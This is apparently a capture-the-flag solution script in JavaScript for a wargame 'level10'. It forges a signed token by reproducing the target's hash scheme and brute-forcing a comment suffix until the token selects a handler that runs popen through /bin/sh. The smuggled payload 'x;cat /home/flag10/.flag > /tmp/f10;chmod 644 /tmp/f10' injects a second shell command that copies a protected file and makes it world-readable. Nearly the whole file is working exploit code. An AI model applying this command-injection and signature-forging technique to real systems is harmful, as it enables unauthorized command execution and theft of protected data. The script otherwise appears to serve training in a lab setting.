// level10 token computer
'use strict';

const fold = seed => f => xs => [...xs].reduce((acc,x) => f(acc)(x), seed);
const hash = fold(0x811c9dc5)(h => x =>
    Math.imul(h ^ x.charCodeAt(0), 0x01000193) >>> 0);

const k0 = hash('1fc').toString(36);   // logger -t appd
const k1 = hash('1d0').toString(36);   // systemctl reload
const k2 = hash('1a4').toString(36);   // ping -c1
console.log('k0(logger)=', k0, 'k1(systemctl)=', k1, 'k2(ping)=', k2);

// Pick handler: we want RCE, so `logger -t appd <cmd>` — but that only logs.
// Actually every _dispatch handler runs popen with the given prefix + xs[1]. So we
// want xs[1] to be a shell command that gets appended after prefix. Popen goes
// through /bin/sh -c "<prefix><cmd>" — so xs[1] can contain shell metachars.
// Simplest: choose the ping prefix (`ping -c1 `), then xs[1] = `x; cat /home/flag10/.flag > /tmp/f10; chmod 644 /tmp/f10`.

// Build:
const CMD = 'x;cat /home/flag10/.flag > /tmp/f10;chmod 644 /tmp/f10';
// _verify: xs[2] = padStart(8,'0') of hash(xs[1]).toString(16)
const sig = (hash(CMD) >>> 0).toString(16).padStart(8, '0');
// _key = hash( xs[0].slice(1) + xs[2].slice(0,2) ).toString(36)
// xs[0] = 'v1' => slice(1) = '1'; xs[2].slice(0,2) = first 2 sig hex chars
const key = hash('1' + sig.slice(0,2)).toString(36);
console.log('sig=', sig, 'key=', key);
// Does key match one of the 3?
const which = key === k0 ? 'logger' : key === k1 ? 'systemctl' : key === k2 ? 'ping' : null;
console.log('handler match:', which);

if (which) {
    console.log('TOKEN=v1:' + CMD + ':' + sig);
} else {
    // Try many small tweaks until one matches
    for (let n = 0; n < 1_000_000; n++) {
        const c = CMD + ' #' + n;
        const s = (hash(c) >>> 0).toString(16).padStart(8,'0');
        const k = hash('1' + s.slice(0,2)).toString(36);
        if (k === k0 || k === k1 || k === k2) {
            console.log('found n=', n, 'sig=', s, 'key=', k,
                'handler=', k===k0?'logger':k===k1?'systemctl':'ping');
            console.log('TOKEN=v1:' + c + ':' + s);
            break;
        }
    }
}
